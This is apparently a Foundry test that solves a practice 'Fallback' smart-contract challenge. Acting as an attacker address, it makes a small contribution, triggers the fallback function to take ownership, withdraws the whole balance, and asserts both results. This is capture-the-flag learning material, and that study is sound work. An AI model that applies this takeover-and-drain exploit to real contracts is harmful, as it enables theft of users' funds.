//SPDX-License-Identifier:MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../../src/levels/Level01_Fallback.sol";

contract Level01Test is Test {
    Fallback public level;
    address attacker = makeAddr("attacker");

    function setUp() public {
        level = new Fallback();
        vm.deal(attacker, 1 ether);
    }

    function test_Exploit() public {
        vm.startPrank(attacker);
        level.contribute{value: 0.0001 ether}();
        (bool success,) = address(level).call{value: 0.0001 ether}("");
        require(success, "ETH transfer failed");
        level.withdraw();
        vm.stopPrank();
        assertEq(level.owner(), attacker, "Not owner!");
        assertEq(address(level).balance, 0, "Not drained!");
    }
}
